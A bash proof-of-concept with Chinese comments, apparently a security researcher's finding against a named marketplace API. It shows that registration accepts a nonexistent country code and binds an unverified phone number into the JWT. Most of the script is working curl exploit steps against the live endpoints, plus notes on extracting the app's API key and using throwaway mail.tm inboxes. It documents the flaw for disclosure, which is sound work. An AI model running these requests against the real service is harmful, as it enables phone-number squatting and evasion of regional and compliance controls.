#!/usr/bin/env bash
# =====================================================================
# OnePlace marketplace-api：注册接口 isoCode 无国家白名单校验
#                        + phoneNumber 零所有权验证即绑定并写入 JWT 声明
# 入口：POST /app/api/v1/registration/{request-registration-otp,verify-registration-otp,register}
# 归类：auth-bypass（身份属性零校验落库并进授权上下文）
# 同族参考：kb#1059（X-API-Key 从 Flutter dart-heap 取法）、kb#1082（注册后可拿到的内部路由契约）
# =====================================================================
#
# ---------- 前置条件 ----------
# 1) 一枚能过网关的 X-API-Key：App 客户端内置常量（dart-heap 明文或抓包），不是账号凭据
# 2) 一个可控收件邮箱：脚本用 mail.tm 自建（也可换任何可收信邮箱）
# 3) 全程 curl --noproxy '*' 直连；走本机代理会得到 403/代理页（最常见假阴性）
# 4) 节奏：注册接口间隔 >=0.3s；mail.tm 间隔 >=3s；同一 tempToken 单次有效
#
# ---------- 判定标准（三条全中即成立）----------
# A) isoCode=ZZ（ISO 3166 中不存在的码）仍 201 SUCCESSFUL_USER_REGISTRATION，
#    且 data.country="UNKNOWN REGION"  -> 注册侧没有国家白名单/合法性校验
# B) 对照 isoCode=US -> 201 且 data.country="UNITED STATES"
#    （证明 country 只是客户端字符串的映射，不是服务端推定的）
# C) 请求体带 "phoneNumber"/"countryCode"（而该轮 OTP 只发往邮箱，请求体从未包含手机号）-> 201，
#    回显 data.phoneNumber="+14155550100"，且同响应 accessToken 的 JWT payload 含
#    "phoneNumber":"+14155550100" -> 未验证手机号已进入授权上下文（不只是资料字段）
#
# ---------- 已证否（同轮实测，别在这上面浪费时间）----------
# * tempToken 严格绑定邮箱：tempToken(D) + email(E) -> 400 BAD_REQUEST（169B）
# * tempToken 单次有效：同一 tempToken 重放 -> 400 BAD_REQUEST
# * 已注册邮箱走 request-registration-otp -> 409 USER_ALREADY_EXISTS（发码阶段即拦截，
#   不存在「免 OTP 覆盖已有账号」路径）
#
# ---------- 影响边界（别夸大）----------
# 已证：国家码与手机号均为纯客户端声明，服务端零校验零验证即落库并写入 JWT。
#       地理/区域门控（国家码驱动的礼品卡目录、支付通道选择、合规限制）与手机号归属语义可被任意声明绕过；
#       任意手机号可被抢占绑定（若该号后续用于登录/找回，即构成冒名与占号前置）。
# 未证：未验证手机号能否直接用于登录/找回 -> 故定 medium，不定 high。
# =====================================================================
set -u

BASE='https://marketplace-api.oneplace-platform.com'
KEY='<REDACTED>'            # 替换为 App 内置 X-API-Key
EMAIL="${EMAIL:-<自建邮箱>}"
PWD='<PASSWORD>'            # 任意满足复杂度口令
DEV='artex-probe'

api(){ curl -sS --noproxy '*' -m 30 -w '\n[HTTP %{http_code} %{size_download}B]\n' "$@"; }

# --- 1) 申请邮箱 OTP（注意：请求体里没有手机号）---
api -X POST "$BASE/app/api/v1/registration/request-registration-otp" \
  -H "X-API-Key: $KEY" -H 'Content-Type: application/json' \
  --data-binary "{\"email\":\"$EMAIL\",\"deviceInfo\":\"$DEV\"}"
# 期望：HTTP 200 {"code":"200","reason":"OTP_EMAIL_SENT"}

# --- 2) 收信并校验，换 tempToken ---
CODE='<邮件里的 6 位码>'
api -X POST "$BASE/app/api/v1/registration/verify-registration-otp" \
  -H "X-API-Key: $KEY" -H 'Content-Type: application/json' \
  --data-binary "{\"email\":\"$EMAIL\",\"code\":\"$CODE\"}"
# 期望：HTTP 200 {"reason":"OTP_VERIFICATION_SUCCESS","data":{"tempToken":"<UUID>"}}

TT='<上一步 tempToken>'

# --- 3) 缺陷一：不存在的国家码 ZZ 仍建号 ---
api -X POST "$BASE/app/api/v1/registration/register" \
  -H "X-API-Key: $KEY" -H 'Content-Type: application/json' \
  --data-binary "{\"tempToken\":\"$TT\",\"firstName\":\"Probe\",\"lastName\":\"Zz\",\"email\":\"$EMAIL\",\"password\":\"$PWD\",\"confirmPassword\":\"$PWD\",\"isoCode\":\"ZZ\",\"appId\":\"ONEPLACE_MARKETPLACE\",\"appPlatform\":\"ANDROID\",\"appVersion\":\"1.3.0\",\"deviceId\":\"$DEV\",\"deviceInfo\":\"$DEV\"}"
# 期望：HTTP 201 {"reason":"SUCCESSFUL_USER_REGISTRATION","data":{"accountId":<n>,"country":"UNKNOWN REGION",...}}
# 对照：isoCode 改成 "US" -> 201 且 data.country="UNITED STATES"

# --- 4) 缺陷二：手机号零验证即绑定（必须换一个新邮箱，重走 1-2 步拿新 tempToken）---
api -X POST "$BASE/app/api/v1/registration/register" \
  -H "X-API-Key: $KEY" -H 'Content-Type: application/json' \
  --data-binary '{"tempToken":"<新 uuid>","firstName":"Probe","lastName":"Phone","email":"<新自建邮箱>","password":"'"$PWD"'","confirmPassword":"'"$PWD"'","isoCode":"US","phoneNumber":"4155550100","countryCode":"+1","appId":"ONEPLACE_MARKETPLACE","appPlatform":"ANDROID","appVersion":"1.3.0","deviceId":"'"$DEV"'","deviceInfo":"'"$DEV"'"}'
# 期望：HTTP 201，data.phoneNumber="+14155550100"、data.countryCode="1"
# 解 accessToken 第二段确认声明确实进了令牌，而不只是资料表：
#   echo "$AT" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | jq .
# 期望 payload 含 "phoneNumber":"+14155550100","countryCode":"1"

# --- 附：mail.tm 自建收件箱取码（可选）---
# curl -sS --noproxy '*' -X POST https://api.mail.tm/accounts \
#   -H 'Content-Type: application/json' \
#   -d '{"address":"<随机名>@fldubai.com","password":"<PASSWORD>"}'
# TOKEN=$(curl -sS --noproxy '*' -X POST https://api.mail.tm/token \
#   -H 'Content-Type: application/json' \
#   -d '{"address":"<同一地址>","password":"<同一口令>"}' | jq -r .token)
# curl -sS --noproxy '*' https://api.mail.tm/messages -H "Authorization: Bearer $TOKEN" | jq -r '.[].subject'